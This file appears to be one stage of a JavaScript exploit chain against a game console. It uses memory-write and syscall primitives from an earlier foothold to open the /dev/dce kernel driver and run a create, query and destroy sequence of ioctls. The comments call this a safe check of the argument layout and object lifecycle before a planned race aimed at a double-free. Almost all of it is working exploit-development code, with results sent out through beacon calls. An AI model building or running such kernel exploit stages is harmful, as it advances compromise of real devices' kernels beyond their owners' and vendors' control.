// Finding 6 — dce ioctl shakedown (v0, non-destructive, NO concurrency).
//
// Confirms on-console, before any race: full open("/dev/dce") works, and the
// decompiled 0xc0588212 arg layout / object lifecycle behave as analyzed.
// Sequential (not a race): open -> create(id) -> query(id) -> destroy(id) ->
// query(id). Single id, alloc always succeeds -> stays in the benign region
// (dce_alloc_eop never fails), so no double-free / no panic path is reachable.
//
// Drops F12's RTM_GET so the one allowed {socket:true} fd-forward is free for
// open(). Swap over payload.js to run; payload.f12.js (leak) and
// payload.probes.js (leak+probes) remain as known-good fallbacks.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
// O_RDWR (= 2) comes from core.js — do NOT redeclare (shared global scope).
const DCE_IOCTL = 0xc0588212; // _IOWR, 0x58-byte arg
const DCE_F = 0x1000; // flags/id word: id = (F>>8)&0x3f = 0x10, gate test 0x3000 passes

const OP_CREATE = 0;
const OP_DESTROY = 1;
const OP_QUERY = 2;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let shake = null;

function mk_dce_arg(op) {
  const a = malloc(0x58);
  for (let i = 0; i < 0x58; i += 8) write64(a + i, 0); // _IOWR copies out; pre-zero
  write32(a + 0x00, op);
  write32(a + 0x04, DCE_F);
  return a;
}

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const create_arg = mk_dce_arg(OP_CREATE);
  const query1_arg = mk_dce_arg(OP_QUERY);
  const destroy_arg = mk_dce_arg(OP_DESTROY);
  const query2_arg = mk_dce_arg(OP_QUERY);

  shake = { backing, create_off: create_arg - backing };

  // open("/dev/dce", O_RDWR): fd forwarded into every later ioctl's arg0.
  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  op.socket = true;
  const cr = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, create_arg]);
  cr.fd = true;
  const q1 = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, query1_arg]);
  q1.fd = true;
  const de = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, destroy_arg]);
  de.fd = true;
  const q2 = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, query2_arg]);
  q2.fd = true;

  // slots: 0 getpid, 1 open, 2 create, 3 query1, 4 destroy, 5 query2
  return [op, cr, q1, de, q2];
}

function poc_main() {
  if (!shake) {
    beacon('DCE0', 'shake missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const fd = slot(1);
  const cr = slot(2);
  const q1 = slot(3);
  const de = slot(4);
  const q2 = slot(5);
  beacon('DCE0', `open=${fd} create=${cr} query1=${q1} destroy=${de} query2=${q2}`);
  flush_beacons();

  const hexq = (off) => {
    let s = '';
    for (let k = 7; k >= 0; k--) s += stage_view.getUint8(off + k).toString(16).padStart(2, '0');
    return s;
  };
  if (cr === 0) {
    // create OUT: GPU VA @ arg+0x08, size (0x170) @ arg+0x10
    beacon('DCE0', `create_out gpu_va=0x${hexq(shake.create_off + 0x08)} size=0x${hexq(shake.create_off + 0x10)}`);
    flush_beacons();
  }

  // ioctl errors come back as -errno (EBUSY 16 = dup id, EINVAL 22 = not found/bad).
  const name = (r) => (r >= 0 ? 'ok(' + r + ')' : 'errno ' + -r);
  const pass = fd >= 0 && cr === 0 && q1 === 0 && de === 0 && q2 < 0;
  beacon(
    'DCE0',
    `verdict open=${fd >= 0 ? 'fd ' + fd : name(fd)} create=${name(cr)} q1=${name(q1)} destroy=${name(de)} q2=${name(q2)}` +
      ` -> ${pass ? 'ABI CONFIRMED (create+query ok, destroy frees, re-query gone)' : 'UNEXPECTED (see values)'}`,
  );
  flush_beacons();
}
